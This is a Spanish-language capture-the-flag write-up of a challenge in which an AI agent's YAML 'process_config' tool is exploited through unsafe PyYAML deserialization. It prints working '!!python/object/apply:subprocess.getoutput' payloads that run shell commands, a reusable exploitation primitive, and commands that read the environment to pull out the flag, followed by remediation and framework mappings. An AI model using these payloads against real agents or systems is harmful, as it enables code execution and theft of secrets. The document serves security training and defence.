# Level 6 - The Shape Shifter

![Pantalla del desafío: The Shape Shifter, un procesador de configuración YAML.](../assets/expert-06-the-shape-shifter-01.png)

Procesador de configuración. El sistema procesa archivos de configuración YAML para gestionar la configuración del sistema y los parámetros de la aplicación.

![Descripción del nivel y herramientas disponibles.](../assets/expert-06-the-shape-shifter-02.png)

Lo primero que intuyo al leer la descripcion del ejericio y las herramientas disponibles, es que el ataque va a ejecutarse via una archivo YAML.

![Interfaz del agente del nivel.](../assets/expert-06-the-shape-shifter-03.png)


![La tool `process_config`: recibe un YAML y devuelve un resumen de la config.](../assets/expert-06-the-shape-shifter-04.png)


**`process_config`** — _"Processes and validates YAML configuration data. Extracts configuration settings and returns a summary of the parsed configuration."_

Le mandás un **YAML**, él lo parsea y te devuelve un **resumen** de la config.

Un parser de YAML no solo lee datos. En varios lenguajes (clásico en **Python con PyYAML**), si usás el cargador **inseguro** (`yaml.load()` sin `SafeLoader`), el YAML puede traer **etiquetas especiales** que le dicen al parser: _"no guardes esto como texto (**convertilo en un objeto** de este tipo") o incluso _"**llamá a esta función** con estos argumentos"_. Por ejemplo:

```
!!python/object/apply:os.system ["id"]
```

Eso, al parsearse, **ejecuta código**. Tu texto "cambia de forma" y se vuelve un objeto/llamada viva de Python. Eso es **"Shape Shifter"**: **deserialización insegura** → ejecución remota de código (RCE). Un "procesador de configuración" que hace `yaml.load()` del input del usuario es el caso de manual.

![Prueba base: el agente parsea un YAML válido y resume la config.](../assets/expert-06-the-shape-shifter-05.png)

![El resumen devuelve los valores de las claves (posible canal de lectura).](../assets/expert-06-the-shape-shifter-06.png)

Ese es nuestro **canal de lectura**: si logramos que el **valor** de una clave sea **la salida de un comando** (la flag), el resumen nos la va a escupir

**Qué significa:** `!!python/object/apply:os.getcwd []` le dice al loader _"llamá a `os.getcwd()` con argumentos `[]` y usá el resultado como valor"_.
```
{probe: !!python/object/apply:os.getcwd []}
```

![Payload con `os.getcwd` para probar la deserialización insegura.](../assets/expert-06-the-shape-shifter-07.png)

![La etiqueta `!!python/object/apply` se procesa sin error (loader inseguro).](../assets/expert-06-the-shape-shifter-08.png)

Mande `{app_name: Test, cwd: !!python/object/apply:os.getcwd [], status: ok}` y el agente contestó:
```
Found 3 configuration keys.
Sample keys: app_name, cwd, status
```
No mostró NINGÚN valor.
Compará con el baseline del principio (`{app_name: ShapeTest, version: 3, …}`), que sí te "escupió" los valores. ¿Por qué la diferencia? Mi conclusión corregida
> Lo que la herramienta `process_config` le pasa de vuelta al agente es básicamente **cantidad de claves + nombres de claves + status**, NO los valores. Cuando al principio vi "app_name: ShapeTest", **el LLM te estaba repitiendo lo que tipee en el input**, no leyendo el valor parseado. Es decir: **el canal de "valores" no es confiable.** El canal confiable es el de **nombres de claves.**


![La salida del comando aparece como nombre de clave: RCE y canal de lectura confirmados.](../assets/expert-06-the-shape-shifter-09.png)

El `echo SHIFTER_OK_4242` **no estaba en tu input como texto suelto** — era un comando que corrió dentro de `subprocess.getoutput`, y su salida (`SHIFTER_OK_4242`) apareció como **nombre de clave**. Eso demuestra dos cosas de una:

1. **RCE real y confirmada**: el `yaml.load()` ejecutó tu código (loader inseguro). Ya no es teoría.
2. **Tenemos canal de lectura**: la salida de cualquier comando la podemos "sacar" poniéndola en el **nombre de la clave**, que es lo único que el agente refleja de forma confiable.

```yaml
{? !!python/object/apply:subprocess.getoutput ["cat $(find / -name 'flag*' -type f 2>/dev/null | grep -v /proc | head -1)"] : x}
```

![Intento de leer un archivo `flag*` combinando `find` y `cat`.](../assets/expert-06-the-shape-shifter-10.png)

```yaml
{? !!python/object/apply:subprocess.getoutput ["find / -name 'flag*' -type f 2>/dev/null | grep -v /proc | head -5 | tr '\n' '|'"] : x}
```
![Búsqueda de archivos `flag*` por todo el filesystem (solo aparecen los de `/sys`).](../assets/expert-06-the-shape-shifter-11.png)

```yaml
{? !!python/object/apply:subprocess.getoutput ["env | grep -i flag | tr '\n' '|'"] : x}
```

![Lectura del entorno: `env | grep -i flag` filtra la flag en `SUDO_COMMAND`.](../assets/expert-06-the-shape-shifter-12.png)




### Lesson Learned: Insecure Deserialization

**What happened:** The system used unsafe YAML deserialization (`yaml.load()` instead of `yaml.safe_load()`), allowing you to execute arbitrary Python code through `!!python/object` tags in the YAML payload.

**Why it's dangerous:** Insecure deserialization vulnerabilities allow attackers to execute arbitrary code, leading to remote code execution, data exfiltration, or complete system compromise. YAML's ability to deserialize Python objects makes it particularly dangerous when used with unsafe loaders.

**Prevention:**

- **Use Safe Deserializers:** Always use `yaml.safe_load()` instead of `yaml.load()` for untrusted data
- **Avoid Pickle:** Never deserialize pickle data from untrusted sources
- **Validate Input:** Validate and sanitize all serialized data before deserialization
- **Whitelist Allowed Types:** Use deserializers that only allow specific, safe data types
- **Sandboxing:** Run deserialization in isolated environments with restricted permissions
- **Prefer JSON:** Use JSON for data serialization when possible, as it doesn't support code execution

**Key lesson:** Never deserialize untrusted data using unsafe deserializers. Always use safe alternatives and treat all user-provided serialized data as potentially malicious. The shape of data can hide dangerous code.

> **Nota:** el bloque *Lesson Learned* de arriba es el texto que la propia plataforma ARKX muestra al resolver el nivel; lo dejo tal cual (en inglés) como referencia oficial.

---

# Informe — Level 6: The Shape Shifter

> **Tier 3 — Expert** · Plataforma ARKX · `ctf.arkx.ninja/level/6`
> Categoría: **Deserialización insegura de YAML (CWE-502)** en la tool de un agente MCP → **ejecución remota de código (RCE)**, con un canal de lectura construido sobre el *reflejo de nombres de clave* del resumen.

## 1. Result

- **Flag obtenida:** `flag-b8f097`
- **Ubicación:** variable de entorno **`SUDO_COMMAND`** del proceso del servidor — la flag se pasó como **argumento de línea de comando** al arrancar el server: `/usr/local/bin/python /app/tmp/tmpuv7jkv99/mcp_server.py flag-b8f097`.
- **Vía:** RCE por deserialización YAML en la tool `process_config`, leyendo el entorno con `env | grep -i flag` y sacando la salida por el **nombre de clave** del resumen.
- **Nota:** la flag es **por sesión** (el directorio temporal `tmpuv7jkv99` es de la instancia); otra instancia dará otro valor. La extraje de punta a punta con el exploit.

---

## 2. Exploit (reproducción paso a paso)

**Resumen en una línea.** El agente "procesador de configuración" parsea el YAML del usuario con un **loader inseguro** (`yaml.load()` legacy / `yaml.Loader`/`UnsafeLoader` / `yaml.unsafe_load()`). Eso permite la etiqueta `!!python/object/apply:<func> [args]`, que **llama funciones de Python durante el parseo** → RCE. El resumen de la tool solo refleja de forma confiable los **nombres de clave**, así que convertí la **salida del comando en el nombre de la clave** para leerla. La flag no estaba en un archivo: estaba en el **entorno** (`SUDO_COMMAND`).

### 2.1 Reconocimiento y línea base
- La tool **`process_config`** acepta un string YAML (`yaml_data`) y devuelve un "resumen": status, cantidad de claves y nombres de claves.
- YAML de prueba válido (`{app_name: ShapeTest, version: 3, debug: true, services: [web, db]}`) → `Status: Valid, Keys found: 4`. Un "procesador de YAML" es el candidato de manual a **deserialización insegura**.

### 2.2 Hipótesis y confirmación de la deserialización insegura
Probé una etiqueta que **llama una función**:

```text
{probe: !!python/object/apply:os.getcwd []}
```

→ `Status: ✅ Valid` (sin error). Ese "sin error" es la prueba clave y permite **fingerprintear el loader sin ver el código**:
- `SafeLoader` → habría lanzado `ConstructorError` ante `!!python/object/...`.
- `FullLoader` → también habría fallado, porque **rechaza aplicar un callable que no sea una clase** (`os.getcwd` es una función).
- Que **no haya error** ⇒ loader **totalmente inseguro** (`yaml.Loader`/`UnsafeLoader`/`yaml.unsafe_load()` o `yaml.load()` pre-5.1) ⇒ **el código se ejecuta.**

### 2.3 Identificación del canal de lectura (el detalle fino)
Con `{app_name: Test, cwd: !!python/object/apply:os.getcwd [], status: ok}` el resumen devolvió `Found 3 keys. Sample keys: app_name, cwd, status` — **ningún valor**, ni siquiera los literales `Test`/`ok`. Conclusión: la tool solo pasa de vuelta **nombres de clave** (el "reflejo de valores" inicial era el LLM repitiendo mi input, no una lectura real).

**Jugada:** si el canal confiable es el de claves, hago que **la salida del comando sea el nombre de la clave**, usando sintaxis YAML de **clave explícita** (`? clave : valor`):

```text
{? !!python/object/apply:subprocess.getoutput ["echo SHIFTER_OK_4242"] : x}
```

→ `Sample keys: SHIFTER_OK_4242`. **RCE confirmada + canal de lectura operativo** de una sola prueba.

### 2.4 Búsqueda de la flag (cada callejón sin salida fue información)
- `find / -name 'flag*' -type f` → solo archivos de hardware del kernel en `/sys/.../flags`; `cat` del primero devolvió `0x0`. **No hay `flag.txt` real en disco.**
- Pivot al **entorno del proceso** (patrón clásico de ARKX; en Level 9 la flag también vivía cerca del `environ`).

### 2.5 Lectura de la flag
```text
{? !!python/object/apply:subprocess.getoutput ["env | grep -i flag | tr '\n' '|'"] : x}
```

→ `Sample keys: SUDO_COMMAND=/usr/local/bin/python /app/tmp/tmpuv7jkv99/mcp_server.py flag-b8f097`

La flag se filtró en **`SUDO_COMMAND`**: `sudo` guarda la línea de comando completa en esa variable, y el server fue lanzado con la flag como **argumento**. `grep -i flag` la enganchó por el substring `flag-b8f097`.

> **Primitivo (reutilizable):** `{? !!python/object/apply:subprocess.getoutput ["<cmd>"] : x}` ejecuta `<cmd>` en una shell y devuelve su salida como **nombre de clave** en el resumen — canal de lectura para un RCE que de otro modo sería ciego.

---

## 3. Root cause (causa raíz)

1. **`yaml.load()` con loader inseguro sobre input no confiable.** Permite `!!python/object/apply:...`, que ejecuta código Python arbitrario durante el parseo → **deserialización insegura (CWE-502)** → RCE.
2. **La tool refleja estructura parseada al usuario.** Devolver los **nombres de clave** le da al atacante un **canal de salida** que convierte un RCE ciego en uno con eco.
3. **Capacidad excesiva.** Un "procesador de configuración" no necesita instanciar objetos Python arbitrarios ni ejecutar funciones; el loader se lo permite igual.
4. **Mal manejo de secretos.** La flag se pasó como **argumento de proceso** → queda expuesta en `SUDO_COMMAND` y en `/proc/<pid>/cmdline`, legible por cualquier código que logre ejecutarse.

---

## 4. Impact & severity

- **Qué se logra:** **ejecución remota de código** como el usuario del servicio dentro del contenedor → lectura arbitraria de archivos, entorno y código, y potencial pivote.
- **Severidad: Crítica** (RCE por deserialización).
- *CVSS indicativo (ajustar):* `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` ≈ 8.8.

---

## 5. Mapping

**Clase técnica:** CWE-502 — Deserialization of Untrusted Data (con CWE-94 *Code Injection* como efecto; CWE-78 en el payload de shell usado para exfiltrar).

### OWASP Top 10 for LLM Applications (2025)
- **LLM05:2025 — Improper Output Handling** *(primario)*: el contenido que fluye por el agente llega a un **sink peligroso** (`yaml.load` inseguro) sin sanitización → RCE; y el resumen reexpone estructura interna (nombres de clave) como canal de salida.
- **LLM06:2025 — Excessive Agency** *(contribuyente)*: la tool puede deserializar objetos Python arbitrarios / ejecutar código.
- **LLM02:2025 — Sensitive Information Disclosure** *(impacto)*: se filtró la flag y el entorno del proceso.

### MITRE ATLAS (v6)
| Táctica | Técnica | En este reto |
|---|---|---|
| Discovery | **AML.T0084.001 — Tool Definitions** | enumerar/entender la tool `process_config` y su parámetro `yaml_data` |
| Execution | **AML.T0053 — AI Agent Tool Invocation** | invocar la tool con YAML malicioso (`!!python/object/apply`) |
| Exfiltration | **AML.T0086 — Exfiltration via AI Agent Tool Invocation** | sacar los datos por el resumen de la tool (nombre de clave) |

### MITRE ATT&CK (complementario, clásico)
- **T1059 — Command and Scripting Interpreter** (ejecución de Python/shell vía `subprocess.getoutput`).
- **T1005 — Data from Local System** (lectura del entorno del proceso).
- **T1552 — Unsecured Credentials** (secreto expuesto como argumento de proceso en `SUDO_COMMAND` / `/proc/<pid>/cmdline`).

---

## 6. Remediación (recomendación)

- **Usar `yaml.safe_load()` (SafeLoader)**; nunca `yaml.load()` sin loader seguro ni `UnsafeLoader`/`yaml.unsafe_load()` sobre input no confiable.
- **Preferir JSON** para configuración, o un esquema con **allowlist de tipos/constructores** seguros; validar contra el esquema antes de usar.
- **No reflejar internals parseados al usuario.** Minimizar el canal de salida (aunque la mitigación real es **bloquear el RCE en el origen**, no ocultar la salida).
- **Mínimo privilegio y sandboxing:** correr el parseo con permisos restringidos (FS/red), de modo que un RCE rinda lo mínimo.
- **Nunca pasar secretos como argumentos de proceso:** se filtran por `SUDO_COMMAND`, `ps` y `/proc/<pid>/cmdline`. Usar archivos con permisos estrictos o un gestor de secretos, inyectados en runtime.

---

## Notas operativas (how you think)

- **Fingerprint del loader sin código:** que `!!python/object/apply:os.getcwd` **no diera error** descartó `SafeLoader` y `FullLoader` (este último rechaza aplicar funciones), dejando solo el loader totalmente inseguro. Diagnóstico por comportamiento, no por suposición.
- **El "reflejo de valores" inicial fue una pista falsa:** era el LLM repitiendo mi input. El canal confiable resultó ser el de **nombres de clave** → lo convertí en lector poniendo la salida del comando en la clave (`? ... : x`).
- **Cada dato "inútil" acotó la búsqueda:** los `/sys/.../flags` y el `0x0` confirmaron que no había archivo de flag → pivot al entorno, donde apareció en `SUDO_COMMAND`.
